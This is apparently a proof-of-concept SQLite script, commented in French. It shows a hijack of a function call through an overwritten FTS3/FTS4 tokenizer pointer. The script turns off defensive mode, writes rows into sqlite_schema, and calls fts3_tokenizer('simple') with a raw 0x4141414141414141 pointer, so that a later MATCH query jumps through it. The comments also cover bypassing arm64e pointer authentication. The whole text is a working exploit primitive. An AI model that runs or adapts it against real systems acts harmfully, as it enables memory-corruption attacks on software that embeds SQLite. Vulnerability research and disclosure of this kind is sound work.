-- Preuve du declenchement d'appel via le tokenizer ecrase (x86_64 : SIGSEGV attendu).
--   rowid 20 : remplace le module 'simple' par le pointeur brut 0x4141414141414141
--   rowid 21 : prepare/execute une requete sur la table FTS4 ft4 (tokenizer simple)
--              -> sqlite3Fts3InitTokenizer appelle m->xCreate(iArg, aArg, ppTok)
--              -> saut vers [0x4141414141414141 + 8] = crash sur x86_64.
-- Controle sans la ligne rowid 21 (pwn2) : VACUUM rc=0 (le simple enregistrement
-- du pointeur ne declenche rien). Sur arm64e, l'appel est un blraaz : un pointeur
-- non signe echoue a l'authentification PAC (crash), il faut un pointeur signe.
.dbconfig defensive off
CREATE TABLE victim(x); INSERT INTO victim VALUES(5);
CREATE VIRTUAL TABLE ft4 USING fts4(body); INSERT INTO ft4 VALUES('hello world');
CREATE VIEW pwn1 AS SELECT 1 AS z;
CREATE VIEW pwn2 AS SELECT 1 AS z;
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(rowid,type,name,tbl_name,rootpage,sql) VALUES(20,'table','pwn1','pwn1',2,'CREATE TABLE IF NOT EXISTS pwn1 AS SELECT fts3_tokenizer(''simple'', unhex(''4141414141414141'')) AS a');
INSERT INTO sqlite_schema(rowid,type,name,tbl_name,rootpage,sql) VALUES(21,'table','pwn2','pwn2',2,'CREATE TABLE IF NOT EXISTS pwn2 AS SELECT count(*) AS c FROM ft4 WHERE ft4 MATCH ''hello''');
